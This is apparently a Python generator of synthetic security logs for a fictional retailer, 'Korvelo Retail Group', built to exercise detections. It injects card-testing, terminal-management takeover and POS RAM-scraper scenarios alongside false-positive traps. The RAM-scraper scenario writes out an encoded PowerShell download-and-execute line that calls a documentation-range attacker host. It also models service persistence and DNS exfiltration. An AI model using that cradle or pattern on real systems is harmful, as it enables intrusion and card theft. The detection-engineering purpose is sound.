#!/usr/bin/env python3
"""
Synthetic log generator for a fictional retail payment network ("Korvelo Retail Group").

Produces one week of logs (2026-12-07 to 2026-12-13, UTC) for five data sources:

  sample_data/pos_transactions.json   POS and e-commerce authorisations   sourcetype=korvelo:pos:txn
  sample_data/tms.log                 Terminal Management System audit    sourcetype=korvelo:tms
  sample_data/windows.json            Security / System / Sysmon / PS     sourcetype=korvelo:windows
  sample_data/dns.json                DNS queries seen by the CDE network sensor   sourcetype=korvelo:dns
  sample_data/firewall.log            CDE perimeter firewall              sourcetype=korvelo:fw

Three attack scenarios are injected on top of a realistic baseline, plus benign
"false-positive traps" that a careless detection would fire on.

No real card data is produced: cards are represented by a random 6-digit BIN and a
random token. All IPs are RFC 1918 or RFC 5737 documentation ranges, and all domains
use the reserved .example TLD.

Usage:  python generator/generate_data.py [--out sample_data] [--seed 1337]
"""
import argparse
import base64
import json
import random
import secrets
from datetime import datetime, timedelta, timezone
from pathlib import Path

START = datetime(2026, 12, 7, tzinfo=timezone.utc)
DAYS = 7

# ---------------------------------------------------------------- environment
STORES = [f"ATH-{i:03d}" for i in range(1, 13)]                 # 12 stores
TERMINALS = [(s, f"T-{s}-{n:02d}") for s in STORES for n in range(1, 6)]  # 60 terminals
POS_HOSTS = [f"POS-ATH-{i:03d}" for i in range(1, 25)]          # 24 POS workstations (2 per store)
PAYMENT_HOST = "10.50.1.10:8443"                                # approved payment switch
ECOM_MERCHANT = "ECOM-0042"

# Attacker infrastructure (RFC 5737 TEST-NET-3)
CT_IP = "203.0.113.45"          # card-testing bot
TMS_ATTACK_IP = "203.0.113.77"  # TMS brute force
ROGUE_HOST = "203.0.113.88:8443"
C2_IP = "203.0.113.66"
EXFIL_DOMAIN = "cdn-sync-telemetry.example"

VICTIM_HOST = "POS-ATH-017"
VICTIM_TERMINAL = "T-ATH-009-02"


def host_ip(host):
    n = int(host.split("-")[-1])
    return f"10.20.{n}.{n}"


def iso(t):
    return t.strftime("%Y-%m-%dT%H:%M:%SZ")


class Gen:
    def __init__(self, seed):
        self.r = random.Random(seed)
        self.txn, self.tms, self.win, self.dns, self.fw = [], [], [], [], []
        self.tokens = [f"tok_{self.r.getrandbits(48):012x}" for _ in range(6000)]
        self.bins = [str(self.r.randint(400000, 559999)) for _ in range(250)]

    # ------------------------------------------------------------ helpers
    def rand_time(self, day, h_from, h_to):
        base = START + timedelta(days=day)
        sec = self.r.randint(h_from * 3600, h_to * 3600 - 1)
        return base + timedelta(seconds=sec)

    def add_txn(self, t, **kw):
        rec = {"timestamp": iso(t), "txn_id": f"TX{self.r.getrandbits(40):010x}".upper()}
        rec.update(kw)
        self.txn.append((t, rec))

    def add_win(self, t, host, channel, code, **kw):
        rec = {"timestamp": iso(t), "Computer": host, "channel": channel, "EventCode": code}
        rec.update(kw)
        self.win.append((t, rec))

    def add_dns(self, t, host, query, qtype="A", answer="NOERROR", process=None):
        rec = {"timestamp": iso(t), "src_host": host, "src_ip": host_ip(host) if host.startswith("POS") else host,
               "query": query, "qtype": qtype, "rcode": answer}
        self.dns.append((t, rec))
        if process and host.startswith("POS"):
            self.add_win(t, host, "Microsoft-Windows-Sysmon/Operational", 22, Image=process,
                         QueryName=query, User="NT AUTHORITY\\SYSTEM")

    def add_fw(self, t, src, dst, dport, action, rule, bytes_out, proto="tcp"):
        line = (f"{iso(t)} fw=CDE-FW01 action={action} src={src} dst={dst} dport={dport} "
                f"proto={proto} rule={rule} bytes_out={bytes_out}")
        self.fw.append((t, line))

    def add_tms(self, t, **kw):
        parts = [iso(t)] + [f'{k}="{v}"' if " " in str(v) else f"{k}={v}" for k, v in kw.items()]
        self.tms.append((t, " ".join(parts)))

    # ------------------------------------------------------------ baseline
    def baseline_pos(self):
        for day in range(DAYS):
            for store, term in TERMINALS:
                for _ in range(self.r.randint(30, 50)):
                    t = self.rand_time(day, 6, 19)   # 08:00-21:00 Athens time
                    rc = self.r.choices(["00", "05", "51", "55", "91"], [96, 1.5, 1.5, 0.7, 0.3])[0]
                    endpoint = PAYMENT_HOST
                    self.add_txn(t, channel="pos", merchant_id=f"M-{store}", store_id=store, terminal_id=term,
                                 amount=round(self.r.lognormvariate(3.0, 0.8), 2), currency="EUR",
                                 card_bin=self.r.choice(self.bins), pan_token=self.r.choice(self.tokens),
                                 entry_mode=self.r.choices(["contactless", "chip", "swipe"], [70, 28, 2])[0],
                                 response_code=rc, host_endpoint=endpoint, auth_ms=self.r.randint(180, 900))

    def baseline_ecom(self):
        for day in range(DAYS):
            for _ in range(self.r.randint(200, 260)):
                t = self.rand_time(day, 5, 22)
                rc = self.r.choices(["00", "05", "51", "14", "54"], [93, 2.5, 2.5, 1, 1])[0]
                self.add_txn(t, channel="ecom", merchant_id=ECOM_MERCHANT, store_id="WEB", terminal_id="WEB-GW",
                             amount=round(self.r.lognormvariate(3.8, 0.7), 2), currency="EUR",
                             card_bin=self.r.choice(self.bins), pan_token=self.r.choice(self.tokens),
                             entry_mode="ecom", response_code=rc, host_endpoint=PAYMENT_HOST,
                             auth_ms=self.r.randint(250, 1400),
                             client_ip=f"198.51.100.{self.r.randint(1, 254)}",
                             device_id=f"fp-{self.r.getrandbits(32):08x}")

    def baseline_tms(self):
        admins = [("it.ops", "10.10.5.21"), ("k.papadakis", "10.10.5.34"), ("svc.tms.sync", "10.10.0.20")]
        for day in range(DAYS):
            # routine logins during business hours
            for user, ip in admins[:2]:
                for _ in range(self.r.randint(1, 3)):
                    t = self.rand_time(day, 6, 16)
                    if self.r.random() < 0.15:   # a fat-fingered password now and then
                        self.add_tms(t - timedelta(seconds=20), event="login", user=user, src_ip=ip,
                                     result="failure", reason="bad_password")
                    self.add_tms(t, event="login", user=user, src_ip=ip, result="success", mfa="push_approved")
            # nightly sync service
            self.add_tms(START + timedelta(days=day, hours=1, minutes=30), event="login", user="svc.tms.sync",
                         src_ip="10.10.0.20", result="success", mfa="n/a_service")
        # FP trap: legitimate config changes inside the change window, by known admins
        for day, (term, param, old, new) in zip([1, 3, 5], [
            (TERMINALS[3][1], "receipt_footer", "Thank you", "Kalá Christoúgenna"),
            (TERMINALS[17][1], "tip_prompt", "off", "on"),
            (TERMINALS[40][1], "contactless_limit", "50", "100"),
        ]):
            t = self.rand_time(day, 8, 12)
            self.add_tms(t, event="config_change", user="it.ops", src_ip="10.10.5.21", terminal_id=term,
                         parameter=param, old_value=old, new_value=new, change_ticket=f"CHG-{7700 + day}")

    def baseline_windows(self):
        for day in range(DAYS):
            for h in POS_HOSTS:
                ip = host_ip(h)
                boot = START + timedelta(days=day, hours=5, minutes=self.r.randint(40, 55))
                self.add_win(boot, h, "Microsoft-Windows-Sysmon/Operational", 1,
                             Image="C:\\KorveloPOS\\pos.exe", ParentImage="C:\\Windows\\explorer.exe",
                             CommandLine="\"C:\\KorveloPOS\\pos.exe\" /store", User=f"KORVELO\\cashier{h[-3:]}")
                # IT inventory script (benign PowerShell, not encoded)
                t = boot + timedelta(minutes=10)
                self.add_win(t, h, "Microsoft-Windows-Sysmon/Operational", 1,
                             Image="C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
                             ParentImage="C:\\Windows\\System32\\svchost.exe",
                             CommandLine="powershell.exe -ExecutionPolicy Bypass -File C:\\IT\\inventory.ps1",
                             User="NT AUTHORITY\\SYSTEM")
                self.add_win(t, h, "Microsoft-Windows-PowerShell/Operational", 4104,
                             ScriptBlockText="Get-CimInstance Win32_OperatingSystem | Select Caption,Version",
                             Path="C:\\IT\\inventory.ps1")
                # POS application logs
                for k in range(3):
                    self.add_win(boot + timedelta(hours=4 * k + 1), h, "Microsoft-Windows-Sysmon/Operational", 11,
                                 Image="C:\\KorveloPOS\\pos.exe",
                                 TargetFilename=f"C:\\KorveloPOS\\logs\\pos_{(START + timedelta(days=day)):%Y%m%d}_{k}.log")
                # FP trap: endpoint security agent scans pos.exe memory (allow-listed)
                self.add_win(boot + timedelta(hours=2), h, "Microsoft-Windows-Sysmon/Operational", 10,
                             SourceImage="C:\\Program Files\\EndpointGuard\\egscan.exe",
                             TargetImage="C:\\KorveloPOS\\pos.exe", GrantedAccess="0x1000")
                # cashier logon
                self.add_win(boot - timedelta(minutes=2), h, "Security", 4624, TargetUserName=f"cashier{h[-3:]}",
                             LogonType=2, IpAddress="-")
                # firewall: approved flows
                for _ in range(self.r.randint(20, 30)):
                    tt = self.rand_time(day, 6, 19)
                    self.add_fw(tt, ip, "10.50.1.10", 8443, "allowed", "CDE-PAYSWITCH", self.r.randint(900, 4000))
                self.add_fw(boot + timedelta(minutes=12), ip, "10.10.0.30", 8530, "allowed", "CDE-WSUS",
                            self.r.randint(2000, 90000))
                self.add_fw(boot + timedelta(minutes=1), ip, "10.10.0.20", 443, "allowed", "CDE-TMS",
                            self.r.randint(1000, 9000))
                # DNS baseline
                for q in ["tms.korvelo.local", "wsus.korvelo.local", "time.korvelo.local", "payswitch.korvelo.local"]:
                    self.add_dns(boot + timedelta(minutes=self.r.randint(0, 30)), h, q)
                # a blocked attempt by Windows to reach the internet (benign, blocked by default deny)
                if self.r.random() < 0.3:
                    self.add_fw(self.rand_time(day, 6, 19), ip, "198.51.100.140", 443, "blocked", "CDE-DEFAULT-DENY", 0)
        # FP trap: signed endpoint-security update installs a service on every POS host on day 2
        for h in POS_HOSTS:
            t = START + timedelta(days=2, hours=9, minutes=self.r.randint(0, 50))
            self.add_win(t, h, "System", 7045, ServiceName="EndpointGuard Update Service",
                         ImagePath="\"C:\\Program Files\\EndpointGuard\\egupdate.exe\"", ServiceStartType="auto start",
                         AccountName="LocalSystem")
            self.add_win(t, h, "Microsoft-Windows-Sysmon/Operational", 11,
                         Image="C:\\Program Files\\EndpointGuard\\egsetup.exe",
                         TargetFilename="C:\\Program Files\\EndpointGuard\\egupdate.exe")

    # ------------------------------------------------------------ scenario 1: card testing
    def scenario_card_testing(self):
        """Bot tests stolen card numbers with tiny amounts on the e-commerce merchant."""
        t = datetime(2026, 12, 8, 3, 10, 0, tzinfo=timezone.utc)
        device = "fp-9a1c44e0"
        for i in range(420):
            t += timedelta(seconds=self.r.randint(2, 6))
            rc = self.r.choices(["00", "05", "14", "54", "51"], [12, 30, 33, 15, 10])[0]
            self.add_txn(t, channel="ecom", merchant_id=ECOM_MERCHANT, store_id="WEB", terminal_id="WEB-GW",
                         amount=round(self.r.uniform(0.5, 1.99), 2), currency="EUR",
                         card_bin=str(self.r.randint(400000, 559999)),
                         pan_token=f"tok_{self.r.getrandbits(48):012x}", entry_mode="ecom", response_code=rc,
                         host_endpoint=PAYMENT_HOST, auth_ms=self.r.randint(250, 900),
                         client_ip=CT_IP, device_id=device)

    # ------------------------------------------------------------ scenario 2: TMS takeover
    def scenario_tms_takeover(self):
        """Brute force on the internet-exposed TMS admin portal, then the payment host
        of one terminal is re-pointed to an attacker-controlled relay."""
        t = datetime(2026, 12, 10, 1, 52, 0, tzinfo=timezone.utc)
        for _ in range(57):
            t += timedelta(seconds=self.r.randint(8, 18))
            self.add_tms(t, event="login", user="admin", src_ip=TMS_ATTACK_IP, result="failure", reason="bad_password")
        t += timedelta(seconds=11)
        self.add_tms(t, event="login", user="admin", src_ip=TMS_ATTACK_IP, result="success", mfa="not_enrolled")
        t += timedelta(minutes=2, seconds=40)
        self.add_tms(t, event="config_change", user="admin", src_ip=TMS_ATTACK_IP, terminal_id=VICTIM_TERMINAL,
                     parameter="host_endpoint", old_value=PAYMENT_HOST, new_value=ROGUE_HOST, change_ticket="none")
        t += timedelta(seconds=35)
        self.add_tms(t, event="config_push", user="admin", src_ip=TMS_ATTACK_IP, terminal_id=VICTIM_TERMINAL,
                     result="success")
        change_time = t
        # transactions from that terminal now route via the rogue host (still approved, so nobody notices)
        for i, (tt, rec) in enumerate(self.txn):
            if rec.get("terminal_id") == VICTIM_TERMINAL and tt > change_time:
                rec["host_endpoint"] = ROGUE_HOST
        return change_time

    # ------------------------------------------------------------ scenario 3: POS RAM scraper
    def scenario_ram_scraper(self):
        h, ip = VICTIM_HOST, host_ip(VICTIM_HOST)
        sysmon = "Microsoft-Windows-Sysmon/Operational"
        t = datetime(2026, 12, 11, 22, 3, 0, tzinfo=timezone.utc)
        # remote support tool exposed to the internet: 9 failed RDP logons, then success
        for _ in range(9):
            t += timedelta(seconds=self.r.randint(5, 25))
            self.add_win(t, h, "Security", 4625, TargetUserName="support", LogonType=10, IpAddress=C2_IP,
                         Status="0xC000006A")
        t += timedelta(seconds=30)
        self.add_win(t, h, "Security", 4624, TargetUserName="support", LogonType=10, IpAddress=C2_IP)
        self.add_fw(t - timedelta(seconds=2), C2_IP, ip, 3389, "allowed", "VENDOR-RDP-TEMP", 48211)

        payload = "IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.66/u.ps1')"
        enc = base64.b64encode(payload.encode("utf-16-le")).decode()
        t = datetime(2026, 12, 11, 22, 14, 3, tzinfo=timezone.utc)
        ps = "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe"
        self.add_win(t, h, sysmon, 1, Image=ps, ParentImage="C:\\Windows\\System32\\cmd.exe",
                     CommandLine=f"powershell.exe -nop -w hidden -enc {enc}", User=f"{h}\\support")
        self.add_win(t + timedelta(seconds=1), h, "Microsoft-Windows-PowerShell/Operational", 4104,
                     ScriptBlockText=payload, Path="")
        self.add_win(t + timedelta(seconds=4), h, sysmon, 3, Image=ps, DestinationIp=C2_IP, DestinationPort=80,
                     Protocol="tcp")
        self.add_fw(t + timedelta(seconds=4), ip, C2_IP, 80, "allowed", "VENDOR-RDP-TEMP", 1532)
        self.add_fw(t + timedelta(seconds=6), ip, C2_IP, 80, "allowed", "VENDOR-RDP-TEMP", 2210)
        mal = "C:\\ProgramData\\Microsoft\\Crypto\\svchostw.exe"
        self.add_win(t + timedelta(seconds=7), h, sysmon, 11, Image=ps, TargetFilename=mal)
        self.add_win(t + timedelta(seconds=12), h, "System", 7045, ServiceName="WinDefendSvcUpdate",
                     ImagePath=mal, ServiceStartType="auto start", AccountName="LocalSystem")
        self.add_win(t + timedelta(seconds=17), h, "Security", 4698, TaskName="\\Microsoft\\Windows\\Sync\\TelemetrySync",
                     TaskContent=f"<Exec><Command>{mal}</Command></Exec>", SubjectUserName="support")
        self.add_win(t + timedelta(seconds=20), h, sysmon, 1, Image=mal, ParentImage="C:\\Windows\\System32\\services.exe",
                     CommandLine=mal, User="NT AUTHORITY\\SYSTEM")
        # memory scraping: open pos.exe every 5 min until the morning, write dump file
        s = t + timedelta(minutes=1)
        end = datetime(2026, 12, 12, 8, 0, 0, tzinfo=timezone.utc)
        while s < end:
            self.add_win(s, h, sysmon, 10, SourceImage=mal, TargetImage="C:\\KorveloPOS\\pos.exe", GrantedAccess="0x1010")
            if s.minute % 30 < 5:
                self.add_win(s + timedelta(seconds=3), h, sysmon, 11, Image=mal,
                             TargetFilename="C:\\ProgramData\\Microsoft\\Crypto\\tmp\\mem.dat")
            s += timedelta(minutes=5)
        # DNS exfiltration of collected data, early morning next day
        s = datetime(2026, 12, 12, 3, 0, 0, tzinfo=timezone.utc)
        for seq in range(150):
            s += timedelta(seconds=self.r.randint(4, 10))
            chunk = secrets.token_hex(self.r.randint(24, 31))
            self.add_dns(s, h, f"{chunk}.{seq:03d}.t.{EXFIL_DOMAIN}", qtype="TXT", process=mal)
            self.add_fw(s, ip, "203.0.113.53", 53, "allowed", "VENDOR-RDP-TEMP", self.r.randint(120, 160), proto="udp")

    # ------------------------------------------------------------ write
    def write(self, out):
        out.mkdir(parents=True, exist_ok=True)
        def dump_json(name, rows):
            rows.sort(key=lambda x: x[0])
            with open(out / name, "w", encoding="utf-8") as f:
                for _, r in rows:
                    f.write(json.dumps(r, ensure_ascii=False) + "\n")
        def dump_lines(name, rows):
            rows.sort(key=lambda x: x[0])
            with open(out / name, "w", encoding="utf-8") as f:
                for _, r in rows:
                    f.write(r + "\n")
        dump_json("pos_transactions.json", self.txn)
        dump_json("windows.json", self.win)
        dump_json("dns.json", self.dns)
        dump_lines("tms.log", self.tms)
        dump_lines("firewall.log", self.fw)
        return {k: len(v) for k, v in [("pos_transactions", self.txn), ("windows", self.win), ("dns", self.dns),
                                       ("tms", self.tms), ("firewall", self.fw)]}


def main():
    ap = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument("--out", default=str(Path(__file__).resolve().parent.parent / "sample_data"))
    ap.add_argument("--seed", type=int, default=1337)
    a = ap.parse_args()
    random.seed(a.seed)
    secrets.token_hex = lambda n, _r=random.Random(a.seed + 1): "".join(_r.choice("0123456789abcdef") for _ in range(n * 2))
    g = Gen(a.seed)
    g.baseline_pos(); g.baseline_ecom(); g.baseline_tms(); g.baseline_windows()
    g.scenario_card_testing(); g.scenario_tms_takeover(); g.scenario_ram_scraper()
    counts = g.write(Path(a.out))
    for k, v in counts.items():
        print(f"{k:18s} {v:>7,d} events")


if __name__ == "__main__":
    main()
